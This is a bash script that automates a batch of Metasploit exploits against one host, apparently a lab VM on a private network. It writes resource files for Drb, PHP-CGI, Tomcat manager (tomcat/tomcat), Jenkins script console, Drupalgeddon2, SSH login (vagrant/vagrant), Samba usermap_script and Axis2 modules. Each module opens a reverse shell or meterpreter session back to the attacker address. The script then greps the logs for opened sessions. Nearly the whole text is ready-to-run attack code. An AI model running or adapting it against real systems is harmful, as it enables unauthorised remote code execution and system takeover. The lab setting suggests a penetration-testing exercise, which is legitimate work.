#!/bin/bash
# Kali: the Part 2 exploit set, one Metasploit console per module so that a hang in one cannot take the rest.
set -u
T=192.168.56.20
L=192.168.56.10
D=/tmp/p2
mkdir -p $D; rm -f $D/*.log $D/*.rc
mkrc(){ cat > "$D/$1.rc"; }

mkrc drb <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
setg LPORT 4444
use exploit/linux/misc/drb_remote_codeexec
set URI druby://192.168.56.20:9000
set PAYLOAD cmd/unix/reverse
run
sleep 25
sessions -l
exit -y
RC

mkrc phpcgi <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
setg LPORT 4445
use exploit/multi/http/php_cgi_arg_injection
set RPORT 80
set TARGETURI /index.php
set PAYLOAD php/meterpreter/reverse_tcp
run
sleep 25
sessions -l
exit -y
RC

mkrc tomcat <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
setg LPORT 4446
use exploit/multi/http/tomcat_mgr_deploy
set RPORT 8080
set HttpUsername tomcat
set HttpPassword tomcat
set PATH /manager
set PAYLOAD java/jsp_shell_reverse_tcp
run
sleep 30
sessions -l
exit -y
RC

mkrc jenkins <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
setg LPORT 4447
use exploit/multi/http/jenkins_script_console
set RPORT 8484
set TARGETURI /
set PAYLOAD java/meterpreter/reverse_tcp
run
sleep 30
sessions -l
exit -y
RC

mkrc drupal <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
setg LPORT 4448
use exploit/unix/webapp/drupal_drupalgeddon2
set RPORT 80
set TARGETURI /drupal/
set PAYLOAD php/meterpreter/reverse_tcp
run
sleep 30
sessions -l
exit -y
RC

mkrc ssh_login <<'RC'
setg RHOSTS 192.168.56.20
use auxiliary/scanner/ssh/ssh_login
set USERNAME vagrant
set PASSWORD vagrant
set STOP_ON_SUCCESS true
set CreateSession true
run
sleep 10
sessions -l
exit -y
RC

mkrc samba <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
setg LPORT 4449
use exploit/multi/samba/usermap_script
set RPORT 445
set PAYLOAD cmd/unix/reverse
run
sleep 25
sessions -l
exit -y
RC

mkrc axis2 <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
setg LPORT 4450
use exploit/multi/http/axis2_deployer
set RPORT 8080
set TARGETURI /axis2/
set PAYLOAD java/jsp_shell_reverse_tcp
run
sleep 30
sessions -l
exit -y
RC

for m in drb phpcgi tomcat jenkins drupal ssh_login samba axis2; do
  echo "=== 2.$m start ==="
  timeout 160 msfconsole -q -n -r "$D/$m.rc" </dev/null > "$D/$m.log" 2>&1
  echo "msf_rc=$? ($m)"
  grep -E "session [0-9]+ opened|Exploit completed|Exploit failed|no session|Auxiliary module|Login Successful|Login Failed|Success: " "$D/$m.log" | tail -3
  echo
done

echo "=== all sessions across the consoles ==="
grep -hE "session [0-9]+ opened" $D/*.log
echo "=== END PART 2 ==="
